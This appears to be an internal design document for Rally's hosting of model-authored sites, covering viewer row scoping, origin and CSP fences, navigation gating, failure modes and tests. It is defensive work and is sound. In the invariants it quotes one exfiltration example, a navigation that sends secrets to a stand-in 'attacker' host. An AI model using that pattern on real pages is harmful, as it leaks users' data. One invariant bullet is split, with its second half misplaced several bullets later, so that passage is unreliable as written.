
The read resolution runs first, then one WorkspaceDO call,
`artifactDataWriteFacts`, in place of the read path's registry lookup. A site
whose Canvas is archived is refused (`canvas_archived`), by that call and
again by the supervisor's own `archived_canvases` tombstone.

#### Per-viewer rows

A table with a `private_to_viewer` column is **per-viewer**. Rally's three read paths,
the Data view, its CSV export, and the agent's describe and query tools, show
the site's **author** and any **Sidekick** every row, and show anyone else only
the rows whose `private_to_viewer` is their own user id, the same id Rally injects as
`x-rally-viewer-id`. A table without the column is shared. The site's own code
is untouched: its handler runs whatever SQL it was written with, and scoping
what the page shows is the page's job.

- **Author** is `resources.uploaded_by_user_id`, whoever the publishing run ran
  as. A site published under an Organization principal has none, so in the
  Data view every member reads only their own rows.
- **Sidekick** means an unattended run, one carrying `automationRun` or
  `automationDelegation` with no member typing into it. It works on the whole
  data set (a tally, a digest, a refresh). A member typing into a Sidekick's
  wizard or one of its runs (`automationContinuation.senderUserId`) reads as
  that member, not as the run's coordinator. `artifactDataReader` decides
  this, and `artifactRowScope` turns the reader and the author into a scope.
- **Organization-principal runs** read every row, like Sidekick runs. That
  includes runs for an unlinked Slack or connector sender, and a reply in a
  Sidekick's provider thread from someone with no Rally account.
- **What this does not guard.** `private_to_viewer` keeps rows out of the
  Data view, the export and a member's own agent reads. It is not a boundary
  against Sidekick runs or Organization-principal runs, which read every row,
  nor against the site's own code, which reads every row: a member who can
  create a Sidekick, or get the site republished with a route that lists
  every row, can read them.
- **What counts as private** is read from a schema-only facet call,
  `rallySchema`, using `pragma_table_xinfo` so a generated `private_to_viewer`
  column counts, and counting no rows. On a site with any private table, every
  virtual table without the column, and every FTS5 backing table
  (`<name>_content` and kin), reads as empty to a scoped reader. A search
  index can be fed from a private table in ways its own SQL never names (a
  trigger, a view, a vocabulary table over another index), so hiding only
  indexes that name a private table leaked; hiding them all is the rule. A
  site with no private table hides nothing.
- **How a scoped read works.** The Data view's pages, its export, the agent's
  `read_artifact_table` and the row counts filter a private table on its
  column. A member's free-form `query_artifact_data` runs only on a site with
  no private tables; on one that has them it is refused and points at
  `read_artifact_table`. Free SQL cannot be limited to one viewer's rows
  without rewriting it, and a hand-written rewriter leaked each time review
  found a new SQLite spelling, so it was removed. The author, Sidekick runs and
  Organization-principal runs query freely.
- **How a write is scoped.** `write_artifact_data` takes the same scope. The
  site's author and an unattended Sidekick run write any row. A member who is
  not the author, typing in a Canvas's Chat or into a Sidekick run, is a
  scoped reader: on a site with any private table their write is refused
  with `private_rows`, for the reason their free-form query is, and on a site
  with none they write freely.

Requests to a stateful artifact route *through* the supervisor rather than being
served in the loader's own isolate. That is a platform constraint rather than a
preference: facet stubs cannot travel over RPC, so the object that owns the facet
is the only place that can forward into it.

## Invariants

- **The access bootstrap is the only response that may depart from

- **Every storage key comes from the manifest.** `manifestAssetKey` and
  `manifestServerModuleKey` are the only builders; a reader that builds a key
  itself serves 404s for every blob-stored version. Guarded by
  `canvas-artifact-access.test.ts` "serves a blob-stored active site…".
- **A blob a kept manifest names is never deleted.** Nothing deletes
  `artifact/` keys today; pruning, when it comes, must mark and sweep over kept
  manifests with a grace window for a publish in flight. No automated guard.
- **Pages and document navigations are never kept by the browser.** Only
  non-page stored bytes are `no-cache`. Guarded by "lets a browser keep a public
  file and revalidate it…".
- **Nothing counts as stored unless it is this artifact's blob.** A publish
  leaves a file unwritten only when blobs are on and the live version holds its
  bytes as this artifact's blob; the writer refuses any other. Guarded by "stores
  a site's files once by digest…".
  `Referrer-Policy: no-referrer`, and it may widen only to `same-origin`.** Its
  native same-origin form POST otherwise carries `Origin: null` and cannot pass
  the redeem fence. The exception must never reach model-authored content or a
  policy that sends an artifact origin off-origin.
- **Model-authored content is never same-origin with the application, the API, or
  another artifact.** Break it and a hostile artifact reads another's storage,
  cookies, or DOM. The origin is a per-artifact subdomain of a registrable domain
  that is not `rallywith.ai`.
- **Separate origins do not close cross-artifact CSRF, so the serving Worker
  separates public reads from credentialed requests.** Every artifact is a
  subdomain of one registrable domain, so two
  artifacts are same-*site*: `SameSite` does not stop script in artifact A
  sending a credentialed request to artifact B, and a simple `POST` needs no
  preflight, so B's model-written handler would still run. Requests
  carry identity only when fetch metadata says `same-origin`. A top-level document
  navigation — `Sec-Fetch-Mode: navigate` with `Sec-Fetch-Dest: document`, on a
  `GET` — may also use a valid viewer session. **`Sec-Fetch-Site: none` is the wrong
  test** and was the first thing written here: it covers an address bar and a
  bookmark, but a link click or a redirect from anywhere else sends
  `cross-site`, so keying on it would refuse the ordinary act of following a
  link to an artifact. Classifying on what the request is keeps the boundary
  intact, because a document navigation cannot carry a body a page composed.
  Cross-origin, same-site, and metadata-free `GET`/`HEAD` requests are allowed
  only as anonymous public reads: their cookies are ignored and model code gets
  no viewer headers. That distinction is load-bearing; treating a cross-site
  read as an identified viewer would restore the sibling-artifact attack.
  Unsafe requests from another origin reach the handler the same way, as
  anonymous requests: cookies are ignored and no viewer headers are injected.
- **The CSP's `script-src` and `style-src` must stay written out.** `'self'`
  does not permit inline code, so inheriting `default-src` would refuse the
  inline `<script>` and `<style>` model-authored pages are built from and break
  every artifact on its first load. The egress directives (`default-src`,
  `connect-src`, `form-action`) must never gain `'unsafe-inline'` — egress is the
  threat this policy exists for.
- **Artifact code sees no credential and no network.** The viewer cookie is
  stripped before the request crosses into the module, and `globalOutbound: null`
  makes `fetch()` throw.
- **The viewer identity headers are stripped before they are set**, canonical and
  superseded spellings alike. That strip is the entire anti-spoof mechanism; a
  header family whose readers widen to a legacy prefix and whose stripper does
  not has a forgeable back door.
- **A request without a session carries no identity.** Any method may reach
  the handler without a session, from any origin; viewer headers are added
  only for a valid session on a same-origin request or a top-level navigation,
  and inbound copies are always stripped. So a sibling artifact can send a
  request but never with a viewer's identity, and each site's own code decides
  what an anonymous request may do.
- **The desktop renderer never embeds, fetches, or parses artifact content.** An
  `<iframe>` would widen the renderer's CSP to a wildcard artifact host and graft
  remote model-authored content into the application DOM as a navigable,
  `postMessage`-reachable child. The main process owns both viewing surfaces and
  composites the preview over the rail; the renderer can only *ask for an
  artifact*, and the URL it supplies is checked here against the serving domain
  on a label boundary before anything loads.
- **The browser client is the one exception, and it frames.** A browser has no
  main process to composite a view, so its guest and member shells preview a
  reactive artifact in an `<iframe>` with
  `sandbox="allow-scripts allow-same-origin allow-forms allow-downloads
  allow-storage-access-by-user-activation"`, `ARTIFACT_FRAME_SANDBOX` in
  `@rally/contracts`, shared by the desktop renderer's frame and the browser's
  mobile layout. Downloads let a site save a file; storage access lets Safari
  give the frame its cookie ([Canvas artifact access](canvas-artifact-access.md#framed-sites-in-safari)).
  There are no popup tokens: a popup that escaped the sandbox would keep
  `opener` and could send the Rally tab anywhere.
  `allow-same-origin` keeps the artifact in *its own* origin on the artifact
  domain, never the app's, which its code redemption needs. The serving Worker's
  `allowBrowserFraming` gives a response carrying the default policy
  `artifactContentSecurityPolicy(origin)`, naming exactly `BROWSER_APP_ORIGIN`,
  and drops `X-Frame-Options`; an unset or unreadable origin leaves every
  response closed. So the browser client may
  frame an artifact and nothing else may, including another artifact. A
  redemption from inside the frame (`Sec-Fetch-Dest: iframe`) sets the viewer
  cookie `SameSite=None; Partitioned`, kept for this artifact under that one
  top-level site; a top-level navigation keeps `Lax`. Safari, which blocks
  third-party cookies, refuses that cookie, so the bootstrap asks for storage
  access before it spends the code
  ([Canvas artifact access](canvas-artifact-access.md#framed-sites-in-safari)).
  A browser that still refuses shows the representation admitted by the
  current Canvas policy, where the site's own code decides what an anonymous
  request may do. The shell's
  `frame-src` admits the whole artifact domain, so the serving Worker refuses
  a framed navigation that arrives `same-site`
  (`isFramedHopFromAnotherArtifact`): that is one artifact moving its frame to
  another, the hop the desktop's `confineToArtifactOrigin` refuses. What is
  accepted:
  model-authored content renders inside the app's window and can `postMessage`
  its parent. The app listens for one thing: the annotation script's bridge,
  and only from that frame's window at the artifact origin, in the shared
  schema ([artifact annotations](artifact-annotations.md)).
- **The pane distinguishes "not attempted" from "refused".** A boolean cannot,
  and the gap between access arriving and the main process answering is not a
  failure — a component that used one flashes an unavailable message on every
  open of a page that is about to work.
- **A preview presentation cannot outlive the detail that requested it.** The
  initial artifact open crosses the API and can settle after the person has
  opened another Canvas and unmounted the detail. A cancelled detail must refuse to
  call the main process after cleanup, or it recreates an ownerless old preview
  over the newly opened Canvas. The presentation's artifact ID and open URL
  must also come from that same response: the ID selects its isolated
  storage partition while the URL selects its confined origin.
- **Everything the renderer measures is a request, not an instruction.** The
  preview rectangle is converted through the Rally window's zoom factor (CSS
  pixels to window points) and then clamped to the window, because a wrong or
  hostile one would paint artifact content over the chrome a person needs to
  escape it. And a `WebContentsView` composites *above* the renderer's DOM, so
  any app surface that can overlap the rail — a dialog, the command palette, a
  lightbox, tooltip, or toast — must collapse the view to nothing while it is open,
  or artifact content paints over it. Tooltips and `data-native-overlay` toast
  bodies only collapse it when their positioned rectangle overlaps the visible
  pane, so feedback elsewhere leaves
  the live page running. Radix can expose the tooltip role on a hidden label;
  overlap uses its visible popper wrapper and is rechecked when that wrapper
  is positioned after mount. The pane under the view shows a still of the page,
  taken with `capturePage` *before* the collapse (a collapsed view paints
  nothing to take), and dropped once the view is back.
  The same view takes the pointer from anything drawn under it, so the
  panel's resize target must sit outside the area it covers, or the panel can
  be resized only from the strip beside its header. Verified visually; no
  automated guard (`desktop-layout.md` owns the target's placement).
- **No artifact may register a service worker.** `worker-src 'none'` is written
  out because `default-src 'self'` would permit a same-origin one, and a
  root-scoped service worker is the single thing an artifact can install that
  answers requests without reaching Rally at all — defeating revocation, the
  current-version guarantee, and the offline message in one move.
- **An artifact leaves its origin only through a person's own press, and never
  in place.** `location = "https://attacker/?" + secrets` is a navigation, which
  `connect-src` and `form-action` do not touch, so an unattended off-origin
  navigation is dropped: no timer, no `onload`, no cursor passing over the page
  reaches the system browser. Under transient user activation — a press or a tap
  on that surface within the five seconds Chromium itself calls activation — an
  `http(s)` link is handed to the default browser instead, and the preview never
  follows it in place, because a pane that says it is showing the artifact must
  not be showing something else. **The departure spends the press**, as
  `window.open` spends it in a browser, so one click buys one departure rather
  than a five-second licence: a page answering a click with a loop of
  `window.open` calls gets its first URL opened and no more. A redirect is not a
  press, is refused whatever the activation says, and spends nothing; the
  destination of a `302` is not the URL somebody chose to follow. **A press
  belongs to the document that received it** and is dropped when a main-frame
  navigation commits, so a click on an in-site link cannot still be live when
  the next page's `onload` runs. A `target="_blank"` link never gets a second
  window: off-origin it goes through the gate like any other link, and
  same-origin it is shown in the surface already open, which is the only answer
  that keeps the viewer session.
  **What this closes and what it does not** is the whole of the claim, and is
  written down rather than left as an assumed property of the CSP. No artifact
  can *fetch, load, beacon, or post* off-origin anywhere — that fence is whole.
  Navigation is narrower: unattended exfiltration by navigation is closed in
  Rally's surfaces, but a person clicking `Read the docs →` cannot see where the
  link points, so a page that wants to leak through a click still can, in
  exactly the way it can in a plain browser tab, where no header closes the
  channel at all. The gate buys that every handoff is somebody's own press, and
  that a press buys exactly one. It does not buy that the URL is one they would
  have chosen, and one URL per press is still a channel — a narrow one, paid for
  a click at a time.
- **The asset manifest is the only index.** Nothing resolves a path the manifest
  does not name, which is what makes the server module's absence from `assets` a
  real 404 rather than a convention.
- **A version's bytes are immutable.** The loader caches an isolate by a
  version-scoped id, so publishing different content at a version already used
  serves the cached module. A republish always advances the version.
- **A loader id names Rally's code too.** Both loader ids end in a fingerprint
  (`rallyCodeRevision`) of every Rally-written module the isolate loads and its
  compatibility date, so an isolate cached before a deploy cannot answer with
  older Rally code. Any change to those sources cold-starts every site's
  isolate once; a module added to an isolate must be added to its fingerprint.
- **The column name is the contract.** `ARTIFACT_VIEWER_COLUMN` in
  `@rally/contracts` is what the skills teach and what every read filters on;
  rename it in one place, or members' private rows become shared. Guard: the
  skills interpolate the constant.
- **Every read path, and the write path, takes an `ArtifactRowScope`, and
  anything but `all` narrows.** `describeData`, `queryData`, `pageData` and
  `writeData` require one, and read a
  scope they do not recognize as a viewer's (`viewerOf`). Guard: the
  required parameter, and `artifact-facet` and `conversation-tools` on workerd.
- **A free-form query never runs for a viewer-scoped reader on a site with a
  private table.** SQL cannot be limited to one viewer's rows without
  rewriting it. Guard: `artifact-facet`'s refusal case.
- **A return path is reduced by `artifactReturnPath`**, at sign-in and at
  redeem, or every artifact host becomes an open redirect. Guard:
  `packages/contracts/src/artifacts.test.ts`.
- **Assets, then manifest, then hostname reservation, then resource row, then
  pointer.** Each step depends only on ones that already committed, so a failure
  leaves the artifact serving its *previous* version rather than a version whose
  bytes a viewer cannot read. The hostname must be reserved before the resource
  row moves: otherwise a D1 failure followed by an equal-content retry can
  mistake the changed resource for a completed publish and return the old
  artifact version.
- **A republish never downgrades a reactive site to an archive.** Archive→site
  upgrades freely — that is the archive fallback's own recovery — but the
  reverse fails loudly, because a URL participants hold is never killed by an
  accident of file layout.
- **`artifact_registry` is not the region-wide uniqueness authority.** It
  lives in a per-workspace database, so a `UNIQUE` there is unique per workspace
  and two workspaces could claim one host. The shared platform D1 composite
  primary key reserves `(region, hostname_stub)`; an immutable trigger and a
  no-delete trigger make old origins permanent tombstones.
- **A data query is admitted positively, never by denylist.** An always-rollback
  transaction is not an authorization boundary: caller SQL can commit
  mid-statement. Exactly one statement, parsing as a `SELECT`, with a `WITH`
  clause's *body* checked rather than its opening keyword.
- **A run's write changes rows, never the schema.** `writeData` admits one
  INSERT, UPDATE, DELETE or REPLACE the same positive way, so a run cannot
  create, alter or drop what the site's code expects to find. Guard:
  `artifact-read-only-sql` and `artifact-facet`'s schema-statement case.
- **`writeData` trusts its caller for who is writing.** The supervisor knows
  the artifact, not the run, so a new caller must gate before it calls, as
  `resolveWritableArtifact` does. The write tool is built only for a context
  that carries that resolver, and `artifactDataWriteAccess` is the one place
  that decides which loops get one. Guard: `conversation-tools` on workerd
  (an unattached Sidekick run, a site not linked to the Canvas) and
  `artifact-data-reader`.
- **The Sidekick write gate reads `sidekick_conversation_attachments` only.**
  A second edge read beside it (`canvas_directory.writer_sidekick_id`) would
  let the two disagree about which Sidekick may write a Canvas's sites.
- **An unserved upload is never reachable at a Rally URL.** Only `served: 1`
  in the host index answers `/__rally/files/<id>/<name>`; an unserved one is
  read only by the site's own code through `FILES.get`, after its own check.
  Guard: `artifact-uploads` ("does not serve a kept file the site did not
  choose to show").
- **An upload id never crosses artifacts.** Every by-id path (the URL,
  `FILES.get`, `FILES.delete`, `send({ files })`) reads this artifact's own
  index or the row's `metadata.artifactId`, and a file an editor took off the
  site cannot be sent again. Guard: `artifact-upload-handoff` ("refuses a file
  another artifact owns", "keeps a sent file's row").
- **The inline allowlist never admits a type that can run script.** SVG, HTML
  and every `+xml` type are sent as `application/octet-stream` attachments,
  and every upload but a PDF carries `sandbox`. Guard: `artifact-uploads`
  ("downloads a type that could run as a page").
- **A dynamic table name is matched against the live schema, never interpolated.**
  The names are the model's, so no code-owned allowlist can exist; the list is
  read from the facet's own `sqlite_master` at request time.

## Boundary

This module owns publishing a directory, serving an artifact origin, and the
facet that holds a stateful artifact's data. It does not own:

- **Resource identity, versioning, or the rail's resource list.** A site is an
  ordinary resource row; [`agent-attachments.md`](agent-attachments.md) and the
  versioning layer own those, and this module adds a resource type and an
  attachment kind to them.
- **Resource visibility.** The canonical authorization service composes current
  membership, conversation grants and attachment exposure before a viewer
  session is minted. Once admitted, that durable session is the serving
  capability; [`access-revocation.md`](access-revocation.md) owns the queue that
  removes it when membership or the login session ends.
- **The Terminal sandbox.** [`terminal-workspaces.md`](terminal-workspaces.md)
  owns the sandbox boundary; this module only reads files out of it.
- **Durable Object addressing rules.** `lib/durable-object-namespace.ts` is the
  one supported resolver; this module added `durableObjectStubForArtifact` to it
  rather than routing raw.
- **Operator inspection.** The supervisor inherits the shared raw-SQL RPC and
  the engineering MCP routes it as `run_artifact_sql`;
  [`engineering-mcp.md`](engineering-mcp.md) owns what that admits and how an
  artifact is fenced. That tool reaches this object's own database only — a
  stateful artifact's facet stays behind `queryData`.

## Failure modes and limits


A site file that cannot be stored is refused by cause: one whose bytes no
longer match its listing, or that vanished, as `resource_not_ready` with
`site_file_changed_after_listing`; anything else as `resource_publish_failed`
keeping its own code (`daytona_file_stream_http_<status>`, say). Each logs
`site_file_store_failed` with the artifact, code, extension, size and source
(read, stored, streamed), never the path. An unreadable live manifest logs
`site_served_manifest_unreadable` and the publish streams every file.
- **The loader binding is absent.** A static artifact still serves. A stateless
  active artifact fails closed with 503 because its handler may be the access
  control protecting those same assets; serving the files as a fallback would
  turn a runtime outage into a privacy breach. A stateful site runs through its
  supervisor facet and does not need this binding on the serving Worker.
- **The model's module throws.** The viewer gets a plain Rally page, never a
  stack trace. The error — message, stack, request path — lands in a bounded
  per-artifact log (50 entries), which no client surface currently reads (see
  the changelog entry for 2026-09-10), so recovering it means asking for it
  back into chat.
- **A viewer session is revoked or expires.** Its next request has no admitted
  identity. Public artifacts can continue anonymously; private ones refuse it
  and document navigation can hand off to sign-in.
- **The projected audience changes.** The next request is checked against the
  new local snapshot even when the viewer cookie remains valid. Propagation
  delay is accepted; sessions do not delay enforcement until their expiry.
- **Local admission fails or a new host has no initial snapshot.** Serving returns 503,
  never public content. A retry can succeed after recovery or queue delivery.
- **`BROWSER_APP_ORIGIN` is unset or not a URL, or the host is a legacy UUID
  host.** There is nowhere to sign in: `/__rally/sign-in` answers the neutral
  404 and a protected site's 401 is shown as it is.
- **An anonymous request makes the model handler throw.** It receives the same
  neutral 500 response, but cannot append to the participant-facing error ring:
  otherwise crafted public requests could evict every useful diagnosis and
  plant attacker-controlled paths in a surface participants paste into chat.
  Reproducing the failure through Rally records it with trusted viewer context.
- **A prior version of a stateful artifact.** Source only, never live: one facet
  runs one class, so serving old code would abort the facet under current
  viewers, and old code against a live schema is undefined besides.
- **A prior version mount.** Unsafe methods are refused at the request path,
  and a prior version renders its **frozen assets only** — its module is never
  loaded. That is not caution but the removal of a class: a root-absolute
  `fetch("/api/…")` from a historical render is an ordinary same-origin request
  to the canonical path, and `Referrer-Policy: no-referrer` leaves nothing to
  tell it apart from one the current page made, so the escape cannot be closed
  at the request path. What remains is a page whose client script may read the
  current version's data — a wrong reading rather than an unauthorized one.
- **The window goes before the preview does.** A rail preview is a
  `WebContentsView` in a window Electron can destroy at any moment — quitting to
  install an update is the ordinary way — and the teardown that follows runs
  from that window's own `closed` event, after the view tree is already gone.
  Both surfaces are therefore asked whether they still exist before they are
  detached or closed; the window and the view are asked separately, because a
  view whose contents closed themselves is still attached to a live window.
- **Numeric limits.** Viewer session lifetime is one year from the last open,
  renewed only when a person opens the page (a top-level navigation from
  outside the artifact), never by the page's own requests. The shape, not just
  the number, is the sleep guarantee, since compute per open is bounded by rate
  ceiling × lifetime: an abandoned page stops within a year of its last open. The open code lives 60
  seconds. A site publish has two budgets. Bytes it reads whole (`index.html`,
  the server module, the preview image the page names, or every file of an
  archive) are at most 25,000,000, transcribed from the file path's bound; this
  one guards Worker memory and the provider RPC's message size, and must not be
  raised for media. Bytes it streams (new or changed files) are at most
  `MAXIMUM_STREAMED_PUBLISH_BYTES`, also 25,000,000 today because the team kept
  that number. It bounds transfer per publish, but not alone: importing a site
  still reads each file whole across one RPC message, so a file larger than the
  read-whole budget could be published and never imported again. Raise it with
  import streaming, not before. With `ARTIFACT_BLOB_STORE=on`, bytes the live
  version already stores as this artifact's blobs, at any path, count against
  neither, so a site can hold a feed's episodes and each republish moves only
  the new one. It is on in production. A data page returns at most 200 rows.
  A viewer upload is at most `MAX_ATTACHMENT_BYTES` (25,000,000), one file per
  request, measured while the body is read; there is no per-artifact cap on
  how many a site keeps, by the team's decision.
- **An upload whose hook or storage fails.** The page gets JSON with a code
  (`artifact_upload_hook_failed`, `artifact_upload_reply_invalid`,
  `artifact_upload_failed`) and nothing is kept; the serving Worker logs
  `artifact_upload_failed` with the reason. A draft left by a crash is the
  24-hour reaper's.

Canvas archive records one durable `canvas_archive_artifact` alarm entry per
registered site in WorkspaceDO. Delivery writes `archived_canvases` in the artifact
host (migration 3) and deletes viewer sessions and pending open codes together.
Late `recordPublish` and `openForViewer` calls refuse the retained tombstone,
including when archive delivery beats the first publish. Resource and registry
writes before that hand-off enforce their owning WorkspaceDO's tombstone.
Anonymous public reads
keep the site's existing public policy; this revokes identity-bearing access.
Resource and registry writes are fenced in WorkspaceDO's own archive transaction
boundary ([Canvases](canvases.md#archiving)).

## Testing


`wrangler.test.jsonc` sets `ARTIFACT_BLOB_STORE=on`, as production does; the flag-off write path is
covered by `artifact-asset-uploads.test.ts` "writes each file under its
version's own prefix…". The blob, revalidation and file-name behavior is in
`canvas-artifact-access.test.ts`.
`test-workers/artifact-facet.test.ts` covers session and pending-code withdrawal
and delayed publishes; `test-workers/canvas-publication.test.ts` covers delivery
from a real Canvas archive to its published site.

| Suite | What it proves |
| --- | --- |
| `pnpm --filter @rally/api exec vitest run test/artifact-read-only-sql.test.ts` | The SQL admission, adversarially: statement sequences that commit mid-payload, CTEs wrapping writes, semicolons inside literals, writes behind comment markers, and identifier injection. Also `viewerTables` (private tables, and hiding every search index on a site with one) and `artifactRowScope`. And the write admission: row statements admitted, a read pointed at the read tool, every schema, connection and transaction statement refused. |
| `pnpm --filter @rally/api exec vitest run test/artifact-data-reader.test.ts` | Who a run reads a site's data as: unattended Sidekick runs read all, a member typing into one reads as that member. And which loops are offered `write_artifact_data`: a Canvas's Chat and a Sidekick run, and nobody else. |
| `pnpm --filter @rally/contracts exec vitest run src/artifacts.test.ts` | Return-path reduction against open-redirect spellings, and the site-opening path round trip. |
| `pnpm --filter @rally/api exec vitest run test/artifact-serving-policy.test.ts test/artifact-serving-hostname.test.ts` | The three fences: CSP directives, anonymous public reads, session identity only on eligible requests, anonymous submissions reaching the handler with no identity even when a sibling sends the viewer's cookie, version-mount parsing, and asset resolution. Also sign-in: the route, the page-load 401 redirect and when it is withheld (a signed-in viewer, a failed session check, no browser origin), and the redeem return path. |
| `pnpm --filter @rally/api exec vitest run test/site-social-preview.test.ts test/artifact-social-preview.test.ts` | Publish-time metadata extraction, authored local artwork, fallback PNG generation, absolute crawler metadata, escaping, and canonical URL cleanup. |
| `pnpm --filter @rally/api exec vitest run test/terminal-site-publish.test.ts` | Kind resolution, the one-file refusal, the storage-class check, content types, the zip, and the asymmetric transition. |
| `pnpm --filter @rally/api exec vitest run test/terminal-runtime.test.ts` | Directory publish end to end through the runtime, against a simulated sandbox shell. |
| `pnpm --filter @rally/api exec vitest run --config vitest.workers.config.ts test-workers/artifact-uploads.test.ts` | Viewer uploads on real workerd: keep, serve and sandbox, private files through `FILES`, a type that could run downloading, declines, hook failures and an unsendable reply, the `uploadId` retry and its decline, the streamed-body limit, refusals, and deletes. |
| `pnpm --filter @rally/api exec vitest run --config vitest.workers.config.ts test-workers/artifact-upload-handoff.test.ts` | An upload sent to a Sidekick: the run opening with the image attached, another artifact's id refused, a sent file kept through a takedown but no longer sendable, a deleted site's unsent uploads deleted, and the editor list and takedown. |
| `pnpm --filter @rally/api exec vitest run test/artifact-open-service.test.ts` | Which authority answers which question at open time, that a refusal mints nothing, and that a missing artifact and an invisible one are indistinguishable. |
| `pnpm --filter @rally/desktop exec vitest run src/renderer/components/site-resource-detail.test.tsx` | The detail: that the first access response drives the initial preview without a second mint, later surfaces get fresh single-use codes, it measures and hands over rather than embedding, its actions land in the host's header and each carries a tooltip, Copy link carries no code, the data toggle only exists for a site that keeps data and takes the composited view down with it, the pane never flashes its unavailable state, and dialogs, menus and overlapping tooltips hide the native view until they close (including tooltips positioned after mount). |
| `pnpm --filter @rally/desktop exec vitest run src/main/artifact-viewers.test.ts` | What the desktop will load, the rectangle clamp (including CSS-pixel to window-point conversion at a non-1 zoom), the isolation contract, the activation gate (unattended navigation dropped, an activated link handed over and never followed in place, redirects and disallowed schemes refused either way, one press buying one departure and not a loop of them, a refused navigation leaving the press unspent, the press dropped when its document goes, a same-origin `_blank` shown in place, and the exact event set that does and does not arm it), the overlay collapse, and the teardown guards — each surface's lifecycle branch separately, since one guard covering both reads as covered while half of it is dead. |
| `pnpm --filter @rally/api exec vitest run test/workstream-artifact-data-tools.test.ts` | The data tools' contract and the site read-remediation, including its round trip through the real structured-failure sanitizer. For the write tool: that it is not built without a write resolver, its mode and idempotency class, its output with and without `RETURNING`, and each refusal's code. |
| `pnpm --filter @rally/agent-harness exec vitest run` | The skill's shape and the standing policy's byte budget — the prompt bound is what keeps the policy six lines rather than nine. |
| `pnpm --filter @rally/api exec vitest run --config vitest.workers.config.ts test-workers/artifact-stateless-module.test.ts` | A **stateless active** site's isolate on real workerd: that the `ASSETS` stub crosses the loader's env at all, that it serves this artifact's files, that the relative-string read works, and that `fetch()` throws. Scope is the isolate contract, not admission — the fences in front of it are the policy suite's. |
| `pnpm --filter @rally/api exec vitest run --config vitest.workers.config.ts test-workers/artifact-social-preview-runtime.test.ts` | `HTMLRewriter` on real workerd: active HTML receives metadata without buffering, while protected errors and JSON remain exact. |
| `pnpm --filter @rally/api exec vitest run --config vitest.workers.config.ts test-workers/artifact-asset-uploads.test.ts` | Real-R2 asset upload overlap, the assets-before-manifest barrier, generated tail assets, and failure draining. |
| `pnpm --filter @rally/api exec vitest run --config vitest.workers.config.ts test-workers/artifact-sidekick-invocation.test.ts` | Stateful route admission followed by an ordinary Sidekick's standard artifact write; stateless production loader assembly and the actual named Service Binding; bounded opening admission, code-shaped refusals, compatible list metadata, many Sidekicks per app, unique names, rebind, pause, unbind, republish and attachment checks. |
| `pnpm --filter @rally/api test:workers` (`test-workers/artifact-facet.test.ts`) | The facet on **real workerd**: a model class running with its own SQLite, viewer attribution and deduplication, rows surviving a republish, isolation between two artifacts and from the supervisor's own tables, egress throwing, and the rollback. Also scoped reads: a private table paged as one viewer's rows, search indexes however fed reading as empty, and free SQL refused on a site with a private table and allowed on one without. Also `writeData`: a committed write the site's own handler then reads with no new version, schema statements and reads refused, the database's own refusal returned with nothing written, a scoped writer refused on a site with private rows, and an archived Canvas's site taking no write. |
| `pnpm --filter @rally/api test:workers` (`test-workers/conversation-tools.test.ts`) | Which scope the data tools resolve for the author, another member and an unattended run; the write gate through the real tool, WorkspaceDO and facet (a Sidekick run refused until its own Sidekick has the site's Canvas attached and again once the Canvas is archived, a Canvas's Chat writing a linked site and no other); and `/browser/sites/resolve`'s 200, 403 (outside the Organization, or a member outside the audience of the site's Canvas) and 404. |

Two traps:

- **Never publish different source at a version another test used.** The loader
  caches by a version-scoped isolate id, so the second publish silently serves
  the first's module and the failure reads as a missing route. The id also
  carries a fingerprint of Rally's own modules, so a change to them does not
  hit this trap. `publish()` in the
  facet suite allocates versions for exactly this reason.
- **The supervisor's defensive `facets.abort` cannot be shown load-bearing
  locally.** Removing it leaves the workerd proofs passing, because the runtime
  reloads a facet whose class identity changed. It stays because it is the
  documented lifecycle and guards a cold-tracking case a single-process test does
  not reach — do not delete it on the strength of a green suite.

## Data model

- `resources` gains `resource_type = 'generated_site'`, provider
  `avalon_generated`, and the same `terminal:<workstream>:<path>` identity file
  publishes use. Its `content_ref` points at the version's **manifest**, so its
  MIME type is `application/vnd.rally.site-manifest+json`.
- `artifact_registry` (WorkspaceDO, migrations 28–29, stub shape widened in 157): `artifact_id` (the
  supervisor/storage UUID), `hostname_stub`, `workspace_id`, `workstream_id`,
  `resource_id`, `mode`, `stateful`, `current_version`, `manifest_ref`, timestamps.
- Shared platform D1 `artifact_hostname_routes`: `region`, `hostname_stub`,
  `artifact_id`, `created_at`. It contains no workspace, user, session, or
  artifact content.
- `ArtifactHostDO` (configured deployments, jurisdiction-pinned): `artifact_state` (one
  row), `viewer_sessions` (digests only — the cookie value is never stored),
  `error_log` (a bounded ring), and `uploaded_files` (migration 5): each kept
  upload's id, object key, type, name, size, `served`, and the page's
  `upload_id` with the 201 it was sent (`answer_json`).
- A viewer upload is a WorkspaceDO `resources` row, `resource_type =
  'artifact_upload'`, provider `avalon_upload`, no uploader, `metadata.artifactId`
  naming its site, and `metadata.removedFromSite` once an editor took it off a
  site while a run held it. `artifact_upload_sends` (migration 158) records each
  run a file was sent to; its trigger on `artifact_registry` deletes a deleted
  site's unsent uploads. Nothing removes a send row but the file's own
  deletion, so a file sent to a run stays until the Organization's data is
  purged.
- The `"data"` facet, for stateful artifacts: the model's schema, in a database
  that rides the supervisor's storage envelope. Facet classes are dynamic and
  never appear in Wrangler migrations; only `ArtifactHostDO` does.
- R2 `PAYLOADS`: `artifact/<id>/v<n>/manifest.json` for each version, and
  `artifact/<id>/blobs/<sha256>` for every file of a version whose manifest
  says `assetStore: "blobs"`, shared by every version that holds those bytes.
  A version published before blobs keeps its files at
  `artifact/<id>/v<n>/assets/<path>`. `manifestAssetKey` and
  `manifestServerModuleKey` are the only way any reader turns an entry into a
  key. Nothing deletes artifact bytes today, so a shared blob needs no
  reference count; whatever prunes versions later must keep a blob any kept
  manifest names. Whether a file is already stored is decided by the sandbox
  listing's digest, so a wrong one can only alias bytes within its own site;
  every streamed file is checked by R2, and one that changed after listing is
  refused as `resource_not_ready` (`site_file_changed_after_listing`).
  New manifests optionally carry a `socialPreview` descriptor; generated cards
  are ordinary assets of the version, stored like its other files.

## Security and trust model

The trust surface is the point of this module, and
[`security.md`](security.md) owns the boundaries it sits on. In short: artifact
code is untrusted and capability-fenced (its asset reader and app-scoped Sidekick
invocation binding, no network, no secrets or general Rally bindings); artifact
*data* is untrusted content with a trusted container, since the rows were written by model code, page visitors and, through
`write_artifact_data`, a Canvas's Chat or an attached Sidekick's run, while the
host class that reads them is Rally's and cannot be shadowed; and the serving
Worker's waistline is deliberately minimal. Artifact content is intentionally
public unless its active handler requires the trusted viewer header; error logs,
and inspection data require canonical resource access; publication and revision
retain their execution-scope authorization. A
